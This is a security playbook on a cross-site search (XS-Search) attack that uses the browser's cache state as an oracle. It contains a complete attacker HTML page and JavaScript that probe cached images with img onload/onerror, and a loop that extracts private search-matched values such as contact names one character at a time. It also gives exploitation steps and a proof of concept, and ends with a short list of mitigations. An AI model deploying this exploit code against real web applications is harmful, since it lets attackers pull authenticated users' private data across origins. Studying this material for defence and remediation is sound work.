# Browser Cache Oracle for XS-Search: Detecting Cached Resource State

## Overview

Apps loading different resources (images, scripts) based on search results → cached by browser → cross-origin attacker page probes via `<img onload/onerror>` whether URL is cached. Boolean oracle: results-present image cached = match; not cached = no match. Character-by-character extraction of private data (emails, contacts, notes). Mitigated by Chrome Cache Partitioning (double-keyed caching).

## Indicators of Vulnerability

- Target loads distinct image/resource URLs based on search result state
- Conditional resource URLs predictable or enumerable
- Browser cache shared across origins (pre-Chrome Cache Partitioning)
- Endpoint accepts query params filtering private user data (`q=`, `search=`, `contact=`)
- No user interaction beyond authenticated session + visiting attacker page

## Exploitation Methodology

1. **ID conditional resource loading** — inspect network requests with/without matching results; find resource URL loading only when results exist (or only when no results).
2. **Confirm URL predictability** — verify conditional resource URL is static or predictable.
3. **Warm cache** — load target search endpoint in cross-origin iframe: `<iframe src="https://target.example.com/search?q=<candidate>">`. If results exist, conditional resource cached.
4. **Probe cache** — `probeCache` function with `<img onload/onerror>`. `onload` = cached (match); `onerror` = not cached (no match).
5. **Enumerate char-by-char** — probe `q=a`, `q=b`, ... `q=z`; extend confirmed prefixes. Use exact-match delimiters (`"`) to reduce false positives.
6. **Repeat across endpoints** — each search endpoint over different data types independently exploitable.

## Example Requests and Responses

### Step 1 — Load search page cross-origin

```html
<iframe src="https://target.example.com/search?q=alice" style="display:none"></iframe>
```

Caches any conditional resources loaded for query `alice`.

### Step 2 — Cache probe

```javascript
function probeCache(url) {
  return new Promise(resolve => {
    const img = new Image();
    img.onload = () => resolve(true);   // cached
    img.onerror = () => resolve(false); // not cached
    img.src = url;
  });
}
```

### Step 3 — Full XS-Search loop

```javascript
const RESULTS_IMAGE = 'https://target.example.com/static/results-found.png';
const SEARCH_BASE   = 'https://target.example.com/search?q=';

async function probeQuery(query) {
  const iframe = document.createElement('iframe');
  iframe.src = SEARCH_BASE + encodeURIComponent(query);
  iframe.style.display = 'none';
  document.body.appendChild(iframe);

  await new Promise(resolve => setTimeout(resolve, 1500));

  const cached = await probeCache(RESULTS_IMAGE);
  document.body.removeChild(iframe);
  return cached;
}

async function enumeratePrefix(knownPrefix) {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  for (const c of chars) {
    const candidate = knownPrefix + c;
    const hit = await probeQuery('"' + candidate + '"');
    if (hit) {
      console.log('[+] Confirmed prefix:', candidate);
      return candidate;
    }
  }
  return null;
}
```

### Attacker page skeleton

```html
<!DOCTYPE html>
<html>
<head><title>XS-Search Cache PoC</title></head>
<body>
<script>
const RESULTS_IMAGE = 'https://target.example.com/static/results-image.png';
const SEARCH_URL    = 'https://target.example.com/search?q=';

function probeCache(url) {
  return new Promise(resolve => {
    const img = new Image();
    img.onload = () => resolve(true);
    img.onerror = () => resolve(false);
    img.src = url;
  });
}

async function xsSearch(prefix) {
  const alphabet = 'abcdefghijklmnopqrstuvwxyz';
  let known = prefix;
  while (true) {
    let found = false;
    for (const ch of alphabet) {
      const q = '"' + known + ch + '"';
      const iframe = document.createElement('iframe');
      iframe.src = SEARCH_URL + encodeURIComponent(q);
      iframe.style.display = 'none';
      document.body.appendChild(iframe);
      await new Promise(r => setTimeout(r, 1500));
      const hit = await probeCache(RESULTS_IMAGE);
      document.body.removeChild(iframe);
      if (hit) { known += ch; found = true; break; }
    }
    if (!found) break;
  }
  return known;
}

xsSearch('').then(result => console.log('Extracted value:', result));
</script>
</body>
</html>
```

## Validation and Impact Demonstration

### CONFIRM

1. Navigate to `https://target.example.com/search?q=knownterm` as authenticated user.
2. In DevTools Network, confirm `RESULTS_IMAGE` fetched.
3. In fresh tab (same session), run `probeCache(RESULTS_IMAGE)` from console → returns `true`.
4. Clear cache → returns `false`.
5. Query non-matching term → different resource or no resource loaded.

### EXPLOIT

1. Host attacker page on separate origin.
2. Victim authenticated to target, opens attacker page.
3. Observe console as characters confirmed iteratively.
4. For contact "alice.smith": `a` → `al` → `ali` → `alice` → `alice.s` → ... confirms value without cross-origin DOM access.

### POC — Minimum viable

```javascript
// Pre-condition: victim authenticated; target loaded search results for "admin" in prior iframe
probeCache('https://target.example.com/static/results-found.png')
  .then(hit => console.log('Search state "admin" → results exist:', hit));
```

**Expected (match):** `true`
**Expected (no match):** `false`

## Key Takeaways

- Conditional resource loading = root cause: any endpoint loading distinct URLs based on filtered user data is potentially exploitable.
- No cross-origin DOM access needed — `img onload/onerror` is intended image loading behavior.
- Chrome Cache Partitioning (double-keyed: `(top-level site, frame site, URL)`) mitigates — older browsers and non-Chrome remain at risk.
- Multiple search endpoints compound impact — each over different data types exploitable independently.
- Remediation: `Vary: Sec-Fetch-Site` at CDN level; avoid loading distinguishably different resources based on sensitive user state; prefer CSS visibility toggling over conditional resource fetching.
